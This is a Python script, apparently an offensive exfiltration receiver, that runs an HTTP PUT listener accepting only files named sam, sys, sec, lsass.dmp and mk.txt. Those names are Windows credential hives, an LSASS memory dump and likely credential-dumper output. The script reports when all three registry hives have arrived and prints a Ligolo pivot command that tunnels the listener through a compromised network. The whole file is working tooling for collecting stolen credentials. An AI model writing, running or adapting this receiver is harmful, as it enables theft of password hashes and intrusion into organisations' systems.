#!/usr/bin/env python3
"""Receive named files over a local HTTP listener into the current folder."""
from http.server import BaseHTTPRequestHandler, HTTPServer
from pathlib import Path
import os
import sys
import tempfile
import time


DEFAULT_PORT = 8082
MAX_SIZE = 1_000_000_000
CHUNK_SIZE = 64 * 1024
ALLOWED_NAMES = {"sam", "sys", "sec", "lsass.dmp", "mk.txt"}


def report(message, color=None):
    if color and sys.stdout.isatty() and "NO_COLOR" not in os.environ and os.environ.get("TERM") != "dumb":
        message = f"\033[{color}m{message}\033[0m"
    print(message, flush=True)


class Upload(BaseHTTPRequestHandler):
    def do_PUT(self):
        self.server.attempts += 1
        attempt = self.server.attempts
        name = self.headers.get("X-Atlas-Name", "")
        if name not in ALLOWED_NAMES:
            report(f"Attempt {attempt}: rejected unexpected filename", "31")
            self.send_error(400, "Unexpected filename")
            return
        try:
            size = int(self.headers.get("Content-Length", "-1"))
        except ValueError:
            size = -1
        if size < 0 or size > MAX_SIZE:
            report(f"Attempt {attempt} ({name}): rejected invalid upload size", "31")
            self.send_error(413, "Invalid upload size")
            return
        destination = Path.cwd() / name
        received = 0
        started = time.monotonic()
        last_report = started
        last_percent = -10
        temporary = None
        report(f"Attempt {attempt} ({name}): started, expecting {size:,} bytes", "33")
        self.connection.settimeout(30)
        try:
            with tempfile.NamedTemporaryFile(mode="wb", prefix=f".{name}.",
                                             dir=destination.parent, delete=False) as output:
                temporary = Path(output.name)
                while received < size:
                    block = self.rfile.read(min(CHUNK_SIZE, size - received))
                    if not block:
                        raise ConnectionError("connection closed before upload completed")
                    output.write(block)
                    received += len(block)
                    percent = 100 if size == 0 else received * 100 // size
                    now = time.monotonic()
                    if received == size or (percent >= last_percent + 10 and now - last_report >= 0.2) or now - last_report >= 2:
                        report(f"Attempt {attempt} ({name}): {received:,}/{size:,} bytes ({percent}%)", "36")
                        last_report, last_percent = now, percent
            os.replace(temporary, destination)
            if size == 0:
                report(f"Attempt {attempt} ({name}): 0/0 bytes (100%)", "36")
        except (OSError, ConnectionError) as error:
            report(f"Attempt {attempt} ({name}): failed at {received:,}/{size:,} bytes ({error})", "31")
            try:
                self.send_error(400, "Incomplete upload")
            except OSError:
                pass
            return
        finally:
            if temporary is not None:
                temporary.unlink(missing_ok=True)
        report(f"Attempt {attempt} ({name}): saved {destination} in {time.monotonic() - started:.1f}s", "32")
        try:
            self.send_response(201)
            self.end_headers()
        except OSError:
            report(f"Attempt {attempt} ({name}): sender disconnected before receiving confirmation", "31")
            return
        self.server.received_files[name] = size
        report(f"Attempt {attempt} ({name}): COMPLETE — HTTP 201 sent to sender", "1;32")
        report(f"Received files ({len(self.server.received_files)}):", "1;34")
        for filename, file_size in sorted(self.server.received_files.items()):
            report(f"  {Path.cwd() / filename}  ({file_size:,} bytes)", "34")
        if {"sam", "sys", "sec"} <= self.server.received_files.keys() and not self.server.transfer_set_announced:
            self.server.transfer_set_announced = True
            report("All 3 files received: sam, sys, sec.", "1;32")
        report("Receiver remains open for more uploads. Press Ctrl+C to stop.", "33")


def parse_port(text):
    text = text.strip()
    if not text:
        return DEFAULT_PORT
    return int(text) if text.isascii() and text.isdigit() and 0 < int(text) < 65536 else None


def open_server(text):
    port = parse_port(text)
    if port is None:
        report(f"Invalid port: {text.strip()} (use 1-65535)", "31")
        return None
    try:
        server = HTTPServer(("127.0.0.1", port), Upload)
    except OSError as error:
        report(f"Cannot listen on {port}: {error}", "31")
        return None
    server.attempts = 0
    server.received_files = {}
    server.transfer_set_announced = False
    return server


def main():
    if len(sys.argv) > 2:
        print("Usage: atlas-upload-server.py [port]", file=sys.stderr)
        return 2
    if len(sys.argv) == 2 or not sys.stdin.isatty():
        server = open_server(sys.argv[1] if len(sys.argv) == 2 else "")
    else:
        server = None
        while server is None:
            server = open_server(input(f"Port to listen on [{DEFAULT_PORT}]: "))
    if server is None:
        return 1
    port = server.server_port
    report(f"Receiving PUT uploads on 127.0.0.1:{port}", "1;32")
    report(f"Ligolo: listener_add --addr 0.0.0.0:{port} --to 127.0.0.1:{port} --tcp", "34")
    report("Waiting for uploads...", "33")
    try:
        server.serve_forever()
    finally:
        server.server_close()
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except (KeyboardInterrupt, EOFError):
        report("\nStopped", "33")
